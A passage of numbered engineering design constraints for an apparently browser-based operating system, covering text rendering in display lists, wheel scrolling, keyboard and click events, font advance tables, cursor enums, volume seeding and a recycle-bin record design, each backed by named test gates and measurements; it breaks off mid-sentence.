293. **A DISPLAY LIST NEEDS A TEXT OP, AND A TEXT RUN IS A HEADER PLUS CONTINUATION RECORDS.**
    "A display list has no text op" was stated in `CLAUDE.md` for four milestones and used in two
    arguments — why the taskbar is page-side (D39) and why a process cannot draw a desktop. Both
    still hold: a shell needs hover, menus and a rubber band, none of which is a drawing op. What
    did not hold is the consequence a reader hit. `src/bin/files.mjs` could draw a row and not what
    the row WAS, so the file manager was columns of amber and blue stripes and the reply was "the
    file system view is not correct". A GUI whose windows cannot render a string cannot have a list
    in it, and a task manager was unwritable for the same reason.
    **A RECORD IS 32 BYTES AND A STRING IS NOT**, so the three candidates were a string table
    appended to the batch (changes the call's payload shape, which the kernel counts in records), a
    kernel-side intern table (new calls, new state, a lifetime to get wrong), and CONTINUATION
    RECORDS. The last is purely additive: the batch stays a whole number of fixed-size ops, the
    kernel still counts records without interpreting them, and `DL_MAX_OPS` already bounds a call
    at 2,048 records — one header plus 24 bytes of UTF-8 each. `encodeTextRun` and `textOfOps` in
    `src/abi.mjs` are declared inverses and the selfTest asserts the round trip, including the two
    cases the arithmetic gets wrong first: a run that exactly fills its last record, and a
    multi-byte character, whose UTF-8 length is not its string length.
    **A HEADER WHOSE DATA IS MISSING IS REFUSED WHOLE**, by the kernel, before anything is drawn:
    half a filename reads as a filename and nothing downstream could tell it from the real one. It
    is the only interpretation the kernel does of a display list, and it is validation and not
    rendering — `src/wm/surface.mjs` is still the one renderer, and it uses the same codec so the
    two are not forming separate opinions about the encoding.
294. **A LIST VIEW MUST MAKE ITS OVERFLOW REACHABLE AND SAY WHERE IN THE LIST IT IS.** `/usr/bin` is
    32 entries, which at a 22 px row is a 736 px surface — a window taller than the work area with
    its last rows under the taskbar. A list taller than its window is the standing problem; what
    changed in M17 is the answer.
    **THIS CONSTRAINT SAID THE OPPOSITE UNTIL M17, AND THE PREMISE IS WHAT WAS FALSIFIED, NOT THE
    JUDGEMENT.** It read **"A LIST VIEW WITH NO WHEEL EVENT MUST STATE ITS OVERFLOW, NOT GROW"**,
    and its argument was that the window ABI delivers `WPTR_DOWN`, `WPTR_UP` and `WPTR_MOVE` and no
    wheel, so a scrollbar would be a control the program cannot receive input for — the
    live-looking-button defect M11 recorded. The surface was therefore capped at `MAX_ROWS` and the
    remainder SAID: "+8 more — run `ls /usr/bin` to see them all", because eight files that do not
    appear to exist is worse than eight files named as absent. **That was correct for the ABI as it
    stood**, and it is kept here rather than deleted, the way `docs/DECISIONS.md` §Corrections keeps
    its two.
    **`WEV_WHEEL` AND `DL_CLIP` REMOVE THE PREMISE.** The ABI now delivers an aimed, signed wheel
    delta and an op that bounds what a row may paint (`src/abi.mjs`, M17), so the cap is gone from
    both list views: `START_ROWS` in `src/bin/files.mjs` and `ROWS_WANTED` in `src/bin/taskmgr.mjs`
    bound the OPENING HEIGHT and no longer the list. The obligation that replaces it has two halves,
    and the second is not optional — a list that scrolls and does not say where it is is a list a
    reader is lost in. So the header carries the position — `<first>-<last> of <total>`, right
    aligned beside the column names — where the old line carried what was unreachable, and the clip
    is what stops the scrolled row above the viewport painting over that header.
    **THE EVIDENCE IS A DRIVEN WHEEL, NOT AN ARGUMENT.** `scripts/check.py`'s `m17` check —
    `check_m17`, over `www/m17.html?proofs=1` — dispatches real `wheel` events over a 40-entry
    directory and records one expectation per clause: `the row at the viewport top changed`, `a row
    overhangs the header`, `and the header survived the scroll, as a pixel` (a PIXEL read, because
    an unclipped row paints over the header and the two worlds are the same display list otherwise)
    and `it clamped at both ends`. `scripts/check.py --negative no-clip` is the world where the
    header clause fails and the clamp clauses hold. The magnitude
    clause is asserted against the delta the page RECEIVED and never against the dispatched number,
    for constraint 297's reason.
    **THERE IS STILL NO SCROLLBAR, AND THAT HALF OF THE OLD ARGUMENT SURVIVED.** A thumb is DRAGGED,
    and press-then-move inside a `files` row is already spoken for: it begins a data-object drag
    (`src/bin/files.mjs:965-973`), whose session belongs to the kernel once it starts (constraint
    243). A second meaning for the same gesture would need the program to decide which one a press
    was for before the motion that distinguishes them. A wheel is aimed and carries no session,
    which is why it is the gesture that landed first.
    **AND A TYPE COLUMN MUST CARRY INFORMATION.** The first legible version printed `fmt?0` on
    every row of `/usr/bin`, which is `fmtName(0)` for a file whose extension nothing maps — that
    is every program in the system. One `lstat` per row buys the execute bit, which is what `ls -l`
    already costs, and the column reads DIR, a format name, PROG, or a dash in that order of
    specificity. The format is shown where there is one because the format is what decides whether
    the row can be DRAGGED, so what a reader sees is what governs the gesture.
295. **A HOVER FLYOUT AND ITS BUTTON ARE ONE HOVER TARGET, WITH A GAP BETWEEN THEM.** The taskbar's
    thumbnail panel sits `TASKBAR_H + 6` px above the bar, so moving the pointer from a button up to
    a thumbnail crosses pixels over NEITHER element — and `pointerleave` on the button closed the
    panel at once, so it closed in that gap every time. Reported as "unable to scroll up to focus
    on a specific process": there was nothing to scroll, the panel was being taken away mid-gesture.
    The close is SCHEDULED (`HOVER_CLOSE_MS`) and entering either the button or the panel cancels
    it, which is what Windows 7 does with the same flyout. `bench/m14-shell/firefox-hover.py` does
    the gesture and `--prove-failure` restores the instant close — in that world the panel is
    reported GONE after the crossing, which is the reader's report reproduced on demand.
    **AND THE CONTROL HAD TO BE ARMED AFTER THE SPAWN**: `Taskbar.sync` rebuilds the button band
    when a window appears, so listeners attached before it are on elements that no longer exist.
    The first version of that control broke nothing, and the gate said so rather than passing.
296. **`/dev/null` TAKES A WRITE, AND IT IS THE ONLY ROW OF A GENERATED MOUNT THAT MAY.**
    `cmd > /dev/null` is the most-used redirection a shell has and it answered EROFS: `/dev` is a
    `SynthFS` with `mutErrno: "EROFS"`, so every row refused a write-open. Found while writing a
    task-manager gate that needed a deliberately busy process — `yes > /dev/null &` failed at the
    open, so there was no busy process and the column under test had nothing in it.
    **IT REUSES `makeSink`, WHICH IS NOT THE MECHANISM M7 DELETED.** That was `/dev/console`: a name
    that opened to a KERNEL OBJECT, with a lifetime and a window behind it, and it went because
    `win_create` replaced its only caller (constraint 211). A sink has no object, no lifetime and no
    capability — it is a counter and an FNV checksum — so the exception is "this one name accepts
    bytes and forgets them", which is the whole semantics of the device. The checksum is why it is
    not a no-op: a sink that ignored its buffer would be visible as one.
    **THREE LAYERS HAD TO AGREE AND THE FIRST TWO ATTEMPTS MISSED ONE EACH.** `openDecision`
    refuses `wantW`; a shell's `>` also passes `O_CREAT`, which the first fix did not excuse; and
    `calls.mjs` refuses a write to a read-only MOUNT *before* consulting the filesystem at all,
    which the second fix did not reach. The rule stays at the mount — it is a property of the mount
    — and the exception is the filesystem's to declare, through `SynthFS.isSink`, because "which of
    my rows is a sink" is not something that call site can know.
    **THE EXCEPTION IS EXACTLY ONE ROW, AND THAT IS ASSERTED**: `echo x > /dev/trace` still answers
    EROFS in `bench/m14-shell/coreutils.py`, which is what makes this a declared sink rather than a
    mount that quietly stopped being read-only. And `truncate("/dev/null")` now REACHES a guard in
    `calls.mjs` that was unreachable and said so — it refuses, correctly, because the lines below it
    hand the decision to the blob store and a synthetic decision has no blob.

297. **A DRIVEN WHEEL DELTA IS IN DEVICE PIXELS, AND THE `wheel` EVENT REPORTS CSS PIXELS.**
    `Input.dispatchMouseEvent type=mouseWheel` takes `deltaY` in device px; the listener receives
    `deltaY / devicePixelRatio`. Measured by `bench/m17-wheel/probe.py` over a grid of four deltas
    at three ratios: the device-px hypothesis fits **12 of 12** samples and the CSS-px hypothesis
    fits **4 of 12** — the four at dpr 1, where the two predictions are the same number. At dpr 1.5
    the delivered values are non-integer (40 → 26.667, 100 → 66.667), which is what rules out a
    clamp; `bench/m16-resize/probe.py` had recorded 120 → 60 and 120 → 120 and two samples at one
    dispatched value cannot tell those apart.
    **SO A CHECK MUST NOT DISPATCH A CONSTANT DELTA AND ASSERT A CONSTANT OFFSET.** That is
    numerically right at dpr 1 and wrong by the ratio everywhere else, with every expectation
    green — the failure M11 and M12 each paid a milestone for (constraint 264) and M16 paid a unit
    defect for. A driver scales its delta by the ratio it is driving at, or asserts against the
    delta the page actually received. The ABI is unaffected: `WEV_WHEEL` carries surface px like
    every other window event (constraint 248), and the page converts on the way in, through the
    scale it already converts a pointer with.

298. **THE WHEEL TRANSPORT DOES NOT COALESCE A SMALL BURST, SO THE KERNEL'S COALESCING IS THE
    KERNEL'S — AND A LARGE UNPACED ONE IT DOES, SO A DRIVER MUST PACE AND COUNT.**
    Twelve wheel events dispatched back-to-back arrive as twelve `wheel` events, at dpr 1, 1.5 and
    2 alike — `bench/m17-wheel/probe.py`'s burst row, 12 → 12 at every ratio. This is the
    permission M17's coalescing proof needs: it asserts `queued: 1, coalesced: 299` over a
    300-notch stream, and that arithmetic only credits the kernel if 300 events reached the page. A
    browser that merged the burst first would have let the transport's coalescing pass for the
    governor's, and `no-wheel-coalesce` could not have turned the clause it claims. Measured
    because the alternative was to assume it.
    **AND IT IS TRUE OF 12 AND FALSE OF 300, WHICH THE PROOF ITSELF FOUND.** A non-passive `wheel`
    listener makes the compositor hand each event to the main thread and WAIT for the ack, and
    events that arrive unacked are coalesced BEFORE SCRIPT SEES THEM. Measured on `www/m17.html`:
    an unpaced 300-notch stream into the window held by `files --no-drain` arrived as **75
    records**; the same 300 into a DRAINING window arrived as 285-300, because the repaints pace
    it. So the transport's coalescing is worst exactly where this proof needs it least, and 12
    survived only because 12 is below the threshold. **A 10 ms gap between notches delivers 300 of
    300**, which is what `WHEEL_GAP_MS` is — a measurement and not politeness. The headline above
    stands as the permission it was measured for and NOT as a general claim: a driver that bursts
    must assert what the page ROUTED, which `thePageRoutedEveryNotch` does, or it credits the
    compositor's merge to the kernel's governor.

299. **A `WEV_KEY` IS EITHER BYTES OR A KEYSYM, AND `a == 0` IS THE DISCRIMINATOR — CHOSEN AFTER
    READING EVERY READER, NOT BEFORE.** A key the browser gives no text for — an arrow, Home, End,
    a Page key, a function key — was dropped at `if (!bytes) return` in `src/wm/winhost.mjs`, so no
    process in this system could receive one and `src/bin/taskmgr.mjs` carried a comment declining
    to advertise keys it could not get. A keysym rides the record `a = 0`, `c = WKEY_*`, dense from
    1 so that a zeroed record cannot decode as one, and `keysymOf` in `src/abi.mjs` is the one
    place the discriminator is read.
    **THE HAZARD WAS A READER THAT TREATS AN EMPTY BYTE ARRAY AS PRINTABLE**, because `keyBytesOf`
    answers `[]` for a length outside 1..4 and a program that did not know the table would act on
    it. `grep -rn keyBytesOf src/bin/` is the measurement `docs/PLAN-SHELL.md` §M18 scheduled, and
    it was run first: **eight call sites across seven programs**, and every one guards —
    `imgview` and `paint` on `bytes.length !== 1`, `winopen` on `bytes.length === 1`, `term` and
    `editor` on `bytes.length === 0`, `files` on `bytes.length === 1`, and `taskmgr` decodes to a
    string and compares it against letters, where `[]` decodes to `""` and matches nothing. The
    eighth, `winopen`'s `describe`, spreads the array into a display string and renders `''`. No
    caller reads an empty array as a key, so the discriminator is free; had one done so the
    fallback was a `mods` bit, which is why the grep came before the ABI.
    **ENTER, TAB AND BACKSPACE ARE BYTES AND MUST STAY BYTES.** `bytesForKey` already spells them
    10, 9 and 127 (`src/wm/terminal.mjs`), every program that reads them reads bytes, and a keysym
    row for any of them would take the key away from all of them. So the two spaces are disjoint by
    construction rather than by convention, asserted BOTH WAYS in `selfTest` — a keysym record
    yields no bytes and a byte record yields no keysym — and a keysym past `WKEY_MAX` reads as 0
    rather than as a number a program would switch on.
    **WHICH IS ALSO WHY ENTER CANNOT BE THE CLAUSE THAT PROVES ANY OF THIS.** Enter reaches a
    process on an unmodified tree, so an Enter assertion is green with the keysym table absent.
    The assertable pair is an arrow MOVING a cursor and Enter then opening the row the arrow
    reached — it fails by naming the wrong file, which is the only shape that cannot pass without
    the keysym. `www/m18.html` proof 2, and `docs/PLAN-SHELL.md` §M18 says it in those words.

300. **A CLICK COUNT IS THE PLATFORM'S, AND IT RIDES THE EVENT THAT CARRIES IT — `mousedown`, NEVER
    `pointerdown`.** A double-click has a threshold the reader configured, so a program that timed
    two presses itself would disagree with every other application on their machine; the browser
    publishes the answer as `event.detail`, and `WPTR_CLICK2`/`WPTR_CLICK3` carry it on the DOWN
    record only — `detail` is meaningful on the UP as well, and a program reading both would open
    a row twice for one gesture.
    **BUT A POINTER EVENT DOES NOT CARRY IT.** Measured by `bench/m18-keys/clickcount.py`, which
    takes a pointer capture exactly as `WinHost.#wirePointer` takes one and prints `detail` per
    event kind for both presses of a driven double-click:

    | event | Firefox 156 | Chrome |
    | --- | --- | --- |
    | `pointerdown` | `[0, 0]` | `[0, 0]` |
    | `mousedown` | `[1, 2]` | `[1, 2]` |
    | `mouseup` | `[1, 2]` | `[1, 2]` |
    | `click` | `[1, 2]` | `[1, 2]` |
    | `dblclick` | `[2]` | `[2]` |

    **THE MEASUREMENT IS THE EVIDENCE AND THE EXPLANATION IS SECONDARY**: both engines agree, so
    this is not an engine quirk to work around, it is where the count lives. The explanation — that
    a pointer event's `detail` is specified as 0 rather than as a click count — is read off
    [Pointer Events Level 3](https://www.w3.org/TR/pointerevents3/) and was not re-derived here;
    the table above was, and it is what the rule rests on.
    **A DOWN RECORD BUILT FROM `pointerdown.detail` THEREFORE CARRIES NO COUNT AT ALL, IN ANY
    ENGINE, FOR ANY DRIVER OR BY HAND.** `src/wm/winhost.mjs:754` does exactly that, and the cost
    is measured rather than argued: `scripts/check.py --only m18` is **15 of 38 expectations red**
    with `presses: 7` and `dblclicks: 0` in the program's own account, and two of M18's three
    negative controls **refuse to score** — `no-handler-table` and `keysym-as-byte` name 7 and 9
    clauses they claim hold and cannot, because the world they were declared against is the one
    where a double-click arrives. `bench/m18-keys/firefox-keys.py` reports the same thing in the
    second engine, and `www/m18.html`'s own `diagnose` names the file and the line rather than
    leaving fifteen evidence blocks for a reader to reconcile.
    **THE FIX IS A LISTENER AND NOT AN ALGORITHM**: keep `pointerdown` for `setPointerCapture` and
    `el.focus()`, and read the bits off a `mousedown` listener on the same element. `send` reads
    only `clientX/clientY/buttons/modifiers`, all present on a MouseEvent, and `pointerdown` fires
    before `mousedown`, so the DOWN-then-UP record order is unchanged.

301. **A PAGE'S ENTRY POINT MUST SIT BELOW EVERY DECLARATION IT READS, AND THE HARNESS PATH IS NOT
    THE PRODUCT PATH.** `www/m17.html` called `main()` about 800 lines above the `const
    LIVE_PROGRAMS` its live branch hands to `stageDesktop`. `main()` runs synchronously and reaches
    `live()` before its first `await`, so the bare URL threw `Cannot access 'LIVE_PROGRAMS' before
    initialization` in BOTH engines — a blank desktop at the URL a reader opens, with the whole
    registered suite green.
    **WHY GREEN: the suite loads `?proofs=1`**, and that branch does not touch the binding until
    the module has finished evaluating. So the opt-in harness exercised the one path that could not
    hit the dead zone, which is constraint 283 read from the other side — the page at the obvious
    URL is the product, and a product whose only coverage is the harness path has none.
    `bench/m17-wheel/firefox-scroll.py` found it by being the first gate to load that URL.
    **BELOW EVERY DECLARATION IS THE ONLY POSITION IN WHICH AN ENTRY POINT CANNOT BE IN A DEAD
    ZONE**, so it is the position it keeps, and `scripts/check_pages.py` cannot find this one:
    `node --check` parses and does not execute (constraint 288), and a TDZ error is a runtime
    error. What catches it is a gate that loads the bare URL — which is what
    `bench/shell-landing/firefox-landing.py` and `bench/m18-keys/firefox-keys.py` both do.

302. **A PUBLISHED ADVANCE TABLE IS EXACT FOR A MONOSPACED RUN AND A STRICT UPPER BOUND FOR A
    PROPORTIONAL ONE, AND THE DIFFERENCE IS WHAT A PROGRAM MAY DO WITH IT.** The renderer owns the
    font; a process owns no measuring capability and must not be given one (constraint 41), so
    `/dev/advance` publishes per-family, per-size glyph widths as DATA and a program sums them.
    Measured by `bench/m19-advance/probe.py`, which replays a real `DL_TEXT` op through
    `src/wm/surface.mjs`'s own `Surface` and then measures **in the context the renderer left** —
    the font string appears nowhere in the measurement path, so the table cannot agree with a font
    the renderer does not use. Chrome 158 and Firefox 156, dpr 1 / 1.5 / 2, 95 code points × 4
    variants × 17 sizes from 10 to 26 px — the figures below — with a second sweep over 26–48 px in
    `results-sizes-26-48.json` agreeing on every clause:

    | claim | measured |
    | --- | --- |
    | a MONO run equals the sum of its advances | **0.0000 px** over 2,448 samples, both engines, all three ratios — and again over a further 1,152 samples at 26–48 px |
    | a PROPORTIONAL run does not | worst **13.2147 px** — `LT-WAVY.TXT` at 26 px, sum 168.6953 against measured 155.4806. It grows with the size: 24.375 px by 48 px |
    | …and the error has ONE SIGN | signed range **−13.2147 .. +0.0000 px**: `sum >= measured`, always |
    | …how large that is relative to the string | worst **8.555%** (`LT-WAVY.TXT` at 22 px, 142.5333 against 131.3000) |
    | one table serves both engines and all three ratios | worst **0.4522 px**, inside the 0.5 px the plan asked for |
    | …and it is ENGINE-shaped, not RATIO-shaped | **0.0000 px** within one engine across dpr 1 / 1.5 / 2 |
    | …and one code point carries that cross-engine worst | the **SPACE**, U+0020. The largest of the other 94 is 0.0208 px; a midpoint table would halve the space to 0.2261 px |
    | a per-SIZE table is necessary, not per-family | scaling one row by size errs **1.6768 px** |

    **SO THE PERMITTED QUESTION IS "WILL THIS DEFINITELY FIT?" AND THE FORBIDDEN ONE IS "EXACTLY HOW
    WIDE IS THIS?"** The renderer kerns, which is why the sum is never narrow; a layout decision
    taken on the sum therefore truncates slightly EARLY and can never overflow its column, and that
    asymmetry is the only reason a non-exact table is usable at all. `advanceWidth` in `src/abi.mjs`
    carries the rule at the one place a caller reads it, and answers **null** — not a guess — for an
    unpriced size or a non-ASCII character, which sends the caller to `DLT_ELLIPSIS` alone.
    **THE TABLE BEING ENGINE-SHAPED RATHER THAN RATIO-SHAPED IS THE OPPOSITE OF WHAT THIS PROJECT'S
    OWN BILLS PREDICTED** (constraints 264, 297, and M11's band), and it follows from the unit:
    `measureText` runs in the canvas's own coordinate space, so a table indexed in SURFACE px needs
    no dpr dimension. Indexing it in CSS px would have reintroduced every one of those defects.

303. **A TABLE INDEXED BY A SIZE NEEDS A DECLARED SET OF SIZES, BECAUSE THE RENDERER HAS NONE — AND
    THE SET MUST BE DERIVED WITH THE ROUNDING THE PROGRAMS ACTUALLY USE.**
    `const size = Math.max(1, op.a2 | 0)` (`src/wm/surface.mjs`) accepts any positive i32, so "per
    size the renderer offers" is not a closed set and nothing can be indexed by it. `TEXT_SIZES` in
    `src/abi.mjs` is that set — `(10, 11, 12, 13, 15, 17, 18, 20, 22, 24, 26)`, SURFACE px, frozen —
    and it is DERIVED rather than chosen: `Math.round(css * ratio)` over the CSS sizes programs draw
    at today (`src/bin/files.mjs` and `src/bin/taskmgr.mjs`) times the ratios {1, 1.5, 2}. **A size
    outside the set has NO ROW, on purpose**, so a program drawing at one lays out with
    `DLT_ELLIPSIS` alone rather than with a wrong advance, and the renderer still accepts it.
    **THE ROUNDING IS A TRAP AND IT COST ONE WRONG SET.** `Math.round` is half-UP; Python's `round`
    is half-to-EVEN. 11 CSS px at dpr 1.5 is 16.5 → **JS 17, Python 16**. A Python-derived set
    publishes a row nothing draws at and omits one two programs do, and it fails SILENTLY in the
    direction a reader cannot see, because an undeclared size falls back by design. Whatever derives
    the set must round the way the renderer's own call site rounds.

304. **A HOVER COALESCES AND A DRAG'S MOVE MUST NOT, AND THE RECORD ITSELF IS WHAT TELLS THEM
    APART.** A hover carries no commitment: only its latest position matters, which is why
    constraint 223's tail replacement is correct for it. A drag's motion samples are a GESTURE —
    the kernel owns the session (constraint 243) and a dropped sample is a path the target never
    saw — so they must all queue. The discriminator is **`c`, which carries `event.buttons`**:
    `!(mods & (WPTR_DOWN | WPTR_UP)) && !(ev.c | 0)` is a hover, and a drag's move fails the second
    term by the record's own contents rather than by the kernel inferring anything about a session
    it would then have to keep in step. `WPTR_MOVE` is deliberately NOT tested —
    `src/kernel/wins.mjs` does not import it and must not come to depend on a bit the page chooses.
    **AND THE MERGE TEST MUST COMPARE THE FULL `mods` WORD**, not a masked part of it. `WPTR_LEAVE`
    is a `WEV_POINTER` whose `mods` is exactly that bit; a merge test that ignored the other bits
    would let a following hover swallow the leave, and a program would keep a lit row for a pointer
    that has gone. Full equality also collapses two consecutive leaves, which is correct — a leave
    carries no position either.

305. **A CURSOR A PROCESS ASKS FOR IS A NUMBER IN A CLOSED ENUM, NEVER A STRING THE PAGE PUTS IN
    CSS.** `cursor` takes `url(...)`, and a `url(...)` is a fetch — so a process that could hand the
    page a cursor keyword could make the page request an arbitrary address, which is a capability no
    `win_set` selector may grant. `WIN_SET_CURSOR` therefore carries a `WCUR_*` value, dense 0..7
    with `WCUR_MAX = 7`; the kernel refuses anything above it with **-EINVAL**; and the page renders
    a keyword it reads out of `WCUR_CSS[v]` in `src/abi.mjs` and never one it was handed. A value
    outside the array's range is DROPPED by the page and counted, so the two refusals are
    independent and a check asserts each separately.
    **THERE IS NO `wait` CURSOR, AND THAT IS A DESIGN CHOICE AND NOT AN OMISSION.** A whole-screen
    busy cursor is a claim about the system that one process must not be able to make;
    `WCUR_PROGRESS` is the bounded form of the same statement and is what a program gets.
    **`WCUR_DEFAULT` IS 0 BECAUSE A WINDOW IS BORN WITH IT.** `SYS_NAME`'s shape — dense from 0 so
    the array is the lookup — plus the fact that an unset cursor must mean the ordinary arrow, which
    is what `win.el.dataset.cursor` being ABSENT distinguishes from its being `"0"`.

306. **A SEED IS NOT A RESEED, AND THE DIFFERENCE IS THE FRESH-VOLUME SIGNAL. CONSTRAINT 28, AT A
    NEW DOOR.** The session's tree is a WRITABLE COPY of the read-only base, copied into the
    journaled volume ONCE (`docs/DECISIONS.md` D40, `src/kernel/seed.mjs`). Constraint 28 forbids
    RESEEDING — "a bad superblock mounts read-only and reports; it never reseeds" — and a copy step
    is exactly how that defect returns: a second copy over a reader's edited tree is silent data
    loss presented as a successful boot. Seeding a FRESH volume is not reseeding, because
    `Store.mount` already writes an initial superblock on one (`src/kernel/store.mjs:246`). So the
    copy MUST be gated on that same signal and on nothing weaker. The gate is one expression,
    `maySeed` in `src/kernel/seed.mjs`, and it is three conjuncts because there are three failure
    worlds to tell apart:
    `store.report.mountable === MOUNT_FRESH && store.mode === MOUNT_RW && !!store.vfs`.
    **NO CONJUNCT IS REDUNDANT, AND THAT WAS MEASURED OVER SIX MOUNT WORLDS** by driving the real
    `Store` through a Map-backed I/O surface under plain Node (`bench/m19a-seed/probe.mjs`, 21
    clauses). After a successful fresh mount `mode` is `rw` exactly as it is for a POPULATED volume
    (`store.mjs:258`, `:276`), so `mode` alone admits the volume this constraint is about.
    `Store.mount` OVERWRITES `report.mountable` to `MOUNT_RO` on two FRESH-volume paths — a refused
    blob-directory listing, so the staging floor is unknown (`:221-224`), and a refused initial
    superblock write (`:254`) — so a gate written on `fsck()`'s own answer admits the measured
    `floor-unknown` world, which carries a VFS and reports `ro`/`ro`. And the boot-lock arm
    (`:184-192`) returns a report with NO VFS at all.
    **`!store.readOnly` IS THE EXPRESSION A READER REACHES FOR FIRST, AND IT IS THE DEFECT.** It is
    true in `fresh` AND in `populated`; `node bench/m19a-seed/probe.mjs --control` substitutes it
    and the run then reports a seed over a volume that already holds a tree — 19 of 21 clauses, the
    two that turn being the populated world's.
    **THE COPY IS STAGED AND PUBLISHED BY ONE RENAME**, so a reader's tree either is the whole base
    or does not exist, and a half-copy left by a page killed mid-copy is REPORTED under
    `SEED_STAGING` and never removed: tidying away a tree the reader did not ask to lose is 28's
    defect wearing an apron. **`scripts/check.py --negative reseed-always` is the world that proves
    the gate holds** — it drops the freshness conjunct and moves the destination aside in the SERVED
    copy of `src/kernel/seed.mjs`, and the second boot then loses the edit the first boot made: 6 of
    44 expectations red, 38 intact. **IT TAKES TWO PATCHES AND NOT ONE, WHICH IS ITSELF A FINDING:**
    dropping the gate alone loses no data, because `VFS.rename` answers ENOTEMPTY onto a non-empty
    directory (`src/fs/vfs.mjs:663`), so an ungated second seed copies 39 files, fails its rename,
    rolls back and leaves the tree alone. The staging-and-rename design is a second guard nobody
    wrote it to be.
    **A REFUSAL IS ASSERTED BY ERRNO NAME, NEVER BY NUMBER, BECAUSE THIS ABI IS NOT LINUX'S.** The
    numbers are WASI preview1's (`docs/ABI.md` §Errors): `EEXIST` is **20** here, `ENOTDIR` 54,
    `EACCES` 2, `EROFS` 69. This milestone's first bench draft asserted 17 for EEXIST and FAILED
    over a correct refusal; the clause reads `errnoName` now, and so does every refusal clause of
    `check_m19a`.

307. **A SIGNED FIELD IN AN UNSIGNED RECORD GETS ONE ACCESSOR THAT UNDOES IT, NEVER A SENTINEL
    EVERY READER MUST REMEMBER.** `WEV_*` records are read with `getUint32` because a key event's
    inline bytes, a resize's cell counts and a `where` flag word are all unsigned
    (`decodeWinEvent`, `src/abi.mjs`). Some fields of some record types are not. The rule is that
    each such field has exactly ONE place its sign is restored, exported from `src/abi.mjs`, and
    that every reader goes through it. There are three, and they are the whole set:
    `pointerAt` (a pointer's x/y — a capture keeps delivering moves after the pointer leaves the
    surface, so a negative x is the NORMAL case and reads back as 4,294,967,289), `wheelAt` (the
    deltas and not the position), and **`itemAt` (`WEV_ITEM`'s index and not its `where`)**.
    **`itemAt` IS THE SECOND INSTANCE OF THE SAME BILL, AND CONSTRAINT 225 IS WHAT THE FIRST ONE
    COST.** M8's critic found a pointer coordinate read raw; the symptom was a coordinate four
    billion px off-surface with nothing thrown anywhere. M20's dismissal is `WEV_ITEM` with
    `a = -1`, which reads back as `4294967295` — so the same defect, in a record type that did not
    exist when 225 was written.
    **THE ALTERNATIVE WAS AN UNSIGNED `0xffffffff` SENTINEL AND IT IS REFUSED**, because it asks
    every reader to remember that `a` is unsigned on this record type and signed one type over. The
    kernel still WRITES the sentinel — `push({type: WEV_ITEM, a: -1, …})` through a `setUint32` is
    `0xffffffff` on the wire — so the asymmetry is real and the accessor is the only place it is
    paid.
    **THE TEST IS `index < 0`, NOT `index === -1`.** A second reason to close a menu with nothing
    chosen is then another negative value rather than a second comparison at every call site.
    **THE SELF-TEST MUST ROUND-TRIP THE SENTINEL THROUGH THE CODEC AND NOT ASSERT THE ACCESSOR ON A
    LITERAL**, which is the trap: `itemAt({a: -1, c: 0})` returns `-1` whether or not the field is
    unsigned, so a clause written that way is green on a build where the accessor is dead code.
    `src/abi.mjs`'s selfTest encodes with `encodeWinEvent`, decodes with `decodeWinEvent`, asserts
    the raw field really is `4294967295`, and only then asserts `itemAt` gives `-1`.

308. **A MENU IS PAGE-SIDE CHROME, BECAUSE `overflow: hidden` CLIPS A SURFACE AND A MENU MUST
    ESCAPE ITS WINDOW.** `.window-body` is `overflow: hidden` (`src/wm/aero.mjs:401`, `:409`), so a
    popup a process draws into its own surface is CUT at the client rectangle: a menu raised near
    the bottom of a frame silently loses its last rows, and the rows it loses are the ones a reader
    was reaching for. There is no clean fix inside the surface — the clip is what keeps a scrolled
    row from painting over its own header (constraint 294, `--negative no-clip`), so removing it to
    make room for a menu trades one reader-visible defect for another.
    So `win_menu` hands the kernel ROWS and the page draws the popup, which is `win_items`' division
    (D39, constraint 275) at a different moment: **the shell draws it and the process owns what it
    says.** Activation comes back as `WEV_ITEM` on the fd the caller is parked on, the kernel
    validates the index against the list IT is holding, and the page decides nothing (constraint
    226).
    **`scripts/check.py --negative menu-in-surface` IS THE WORLD THAT DEMONSTRATES IT, AND IT IS THE
    WIDEST CONTROL IN THIS SUITE**: `src/bin/files.mjs --menu-in-surface` draws its own popup into
    its surface instead, and 46 of `check_m20`'s 61 expectations turn, 15 intact. It is wide because
    a program drawing its own menu raises no `win_menu` at all, so every clause downstream of the
    call has nothing to read — which is the honest shape of the failure and is why the failing set
    is named one by one in `_MENU_IN_SURFACE_FAILS` rather than left as "most of them".
    **THE CLAUSE THAT CARRIES IT ASSERTS THE POPUP EXTENDS PAST `.window-body`'s RECTANGLE,
    DOWNWARDS, AS A GEOMETRY READ** — not that a popup exists. A popup that exists and fits proves
    nothing about the clip.
    **THE CLIP IS NOW THE WHOLE ARGUMENT, AND IT DID NOT USED TO BE.** `CLAUDE.md` listed three
    things a process could not draw a shell with: hover, a menu that outlives a button press, and a
    rubber band. **M19 DELIVERED HOVER** — a buttonless `WPTR_MOVE` with `c = 0` (constraint 223,
    reversed on a measurement) — so that leg is gone, and a reader auditing this constraint will not
    find it. What remains is the clip, which is structural, plus the fact that a menu must survive
    the release of the button that raised it while `win_menu`'s caller is parked on one reply.

## What M21 measured

309. **A DURABLE FACT A REPAIR NEEDS MUST LIVE WHERE THE INTEGRITY FIELD IS, AND ON THIS VOLUME
    THAT MEANS A JOURNAL RECORD AND NOT FILE DATA.** A journal record, the superblock and the image
    each carry a CRC-32 (`src/fs/journal.mjs:10`, `src/fs/superblock.mjs:56`, `src/fs/image.mjs:53`)
    and **a BLOB CARRIES NONE**: `blobName` is `${ino}.${gen}` and
    `grep -n "crc\|checksum" src/kernel/store.mjs` returns nothing. So a fact held as a file's bytes
    is neither detectably corrupt nor reachable by `scripts/fsfuzz.py`'s three-second gate, which
    runs over `src/fs/` and never touches OPFS.
    **THE RECYCLE BIN'S ORIGIN RECORD IS A SYMLINK FOR THAT REASON AND NOT FOR TIDINESS.**
    `vfs.symlink` stores its `target` **verbatim in ONE journal record** and applies no `NAME_MAX`
    to it, and `readlink` returns it, so the whole origin path is CRC-covered and inside the fuzz
    gate; the delete's time is the record's own `t`. A delete is then **two** records. A regular-file
    sidecar costs **three**, is outside both the CRC and the gate, and adds a half-state the symlink
    does not have — **765 `empty-origin` cases** where the CREATE landed and the COMMIT did not.
    Measured in `bench/m21-bin/probe.mjs`: four candidate designs × both orders, torn at every
    truncation offset and every single-bit flip, replayed through the real `VFS.applyOp` under
    fsck's own stop-at-first-rejection rule, plus restore's two orders and the record codec's own
    6,153-case fuzz — **26,403 cases in 0.54 s**.
    **THE DESIGN THAT ENCODES THE ORIGIN INTO THE BIN ENTRY'S FILENAME IS REJECTED, AND IT IS THE
